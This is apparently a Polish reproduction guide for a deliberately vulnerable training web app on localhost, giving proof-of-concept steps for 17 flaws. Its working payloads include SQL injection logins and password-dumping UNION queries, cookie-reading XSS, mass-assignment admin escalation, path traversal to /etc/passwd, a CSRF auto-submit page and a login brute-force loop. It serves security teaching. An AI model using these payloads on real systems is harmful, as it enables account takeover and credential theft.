# Kroki reprodukcji podatności

Dla każdej podatności z [VULNERABILITIES.md](VULNERABILITIES.md) — minimalny PoC.
Aplikacja musi działać na `http://localhost:3000` (`npm run seed && npm start`).

---

## #1 SQL Injection w logowaniu

W formularzu `/login`:
- **username:** `admin' --`
- **password:** `cokolwiek`

→ zalogowany jako admin (komentarz `--` ucina warunek hasła).

Alternatywa: `' OR 1=1 --` jako username.

---

## #2 SQL Injection w wyszukiwarce postów

URL:
```
http://localhost:3000/posts?q=%25%27%20UNION%20SELECT%20id%2C%20username%2C%20password%2C%20email%2C%20%27%27%20FROM%20users%20--%20
```
(czyli `%' UNION SELECT id, username, password, email, '' FROM users -- `)

→ zamiast postów dostajesz listę z hasłami userów (renderowane w miejscu `title`).

---

## #3 Hasła plain text

```bash
sqlite3 vulnerable/app.db "SELECT username, password FROM users;"
```
Lub po SQLi z #1/#2 — widoczne w odpowiedzi. Lub po IDOR z #8.

---

## #4 Mass Assignment → eskalacja do admina

```bash
curl -X POST http://localhost:3000/register \
  -d "username=evil&password=evil&email=e@e&is_admin=1"
```
Zaloguj się jako `evil`/`evil` — UI pokazuje `(admin)`.

---

## #5 Stored XSS w komentarzach

1. Zaloguj jako alice/`password1`.
2. Wejdź na `/posts/1`, w komentarzu wpisz:
   ```
   <script>alert('XSS-comment-'+document.cookie)</script>
   ```
3. Odśwież — alert wykonuje się u każdego oglądającego post.

---

## #6 Stored XSS w treści postu

1. `/posts/new`, treść: `<img src=x onerror="alert('XSS-post')">`
2. Otwórz nowy post → alert.

---

## #7 Reflected XSS w wyszukiwarce

URL:
```
http://localhost:3000/posts?q=%22%3E%3Cscript%3Ealert(1)%3C/script%3E
```
(czyli `q="><script>alert(1)</script>`)

→ JS wykonuje się natychmiast.

---

## #8 IDOR + ujawnione hasło

Bez logowania:
```
http://localhost:3000/users/1
```
→ widzisz hasło admina, email, flagę admin. Iteruj `1`, `2`, `3`, … po wszystkich userach.

---

## #9 Brak autoryzacji adminowej

Po rejestracji konta (lub trywialnym `is_admin=1` z #4) zalogowany użytkownik może wszystko, co admin — bo nigdzie nie ma sprawdzenia roli.

---

## #10 Insecure file upload → XSS w domenie

1. Stwórz plik `xss.html`:
   ```html
   <script>alert('xss-from-upload-'+document.cookie)</script>
   ```
2. Zaloguj się, `/files`, wgraj `xss.html`.
3. Otwórz `http://localhost:3000/uploads/xss.html` → JS w domenie aplikacji, czyta cookie sesji.

Wariant SVG: `xss.svg` z osadzonym `<script>` (otwarcie w nowej karcie).

Wariant z double extension: `webshell.php.jpg` przejdzie (gdyby aplikacja stała za PHP).

---

## #11 Path Traversal w `/files/download`

```bash
curl "http://localhost:3000/files/download?name=../../../../etc/passwd"
```
→ zawartość `/etc/passwd` (lub odpowiednika na Twoim systemie).

---

## #12 Brak CSRF

Strona atakującego (zewnętrzna) z formularzem auto-submit:
```html
<form action="http://localhost:3000/posts/new" method="POST">
  <input name="title" value="hacked">
  <input name="body" value="hacked by csrf">
</form>
<script>document.forms[0].submit()</script>
```
Zalogowana ofiara odwiedza tę stronę → post tworzony w jej imieniu.

---

## #13 Słaba sesja

Otwórz DevTools → Application → Cookies → `connect.sid`:
- brak `HttpOnly` → czytelne z JS (potwierdza działanie #5/#6 w realu),
- brak `Secure`, brak `SameSite`.

Sekret `secret123` w repo → atakujący zna sekret, może podpisać własny cookie sesji.

---

## #14 Brak nagłówków bezpieczeństwa

```bash
curl -I http://localhost:3000/
```
Brak: `Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options`,
`Referrer-Policy`, `X-Frame-Options`.

Test clickjackingu: osadź aplikację w `<iframe>` z innej strony — działa.

---

## #15 Verbose errors

URL który wywoła błąd (np. zbyt długi parametr powodujący wyjątek SQLite):
```
http://localhost:3000/posts/abc'
```
→ pełny stack trace + zapytanie SQL w odpowiedzi.

---

## #16 Brute force loginu

```bash
for pw in admin admin123 password 123456 qwerty; do
  curl -s -o /dev/null -w "%{http_code} $pw\n" \
    -X POST http://localhost:3000/login \
    -d "username=admin&password=$pw"
done
```
Brak limitu prób, brak opóźnień, brak blokady — odpowiedzi 302 (sukces) vs 200 (porażka).

---

## #17 Brak walidacji wejścia

```bash
curl -X POST http://localhost:3000/register \
  -d "username=$(python3 -c 'print("A"*100000)')&password=x&email=nope"
```
Aplikacja zapisze 100k znaków bez problemu, email bez walidacji formatu.
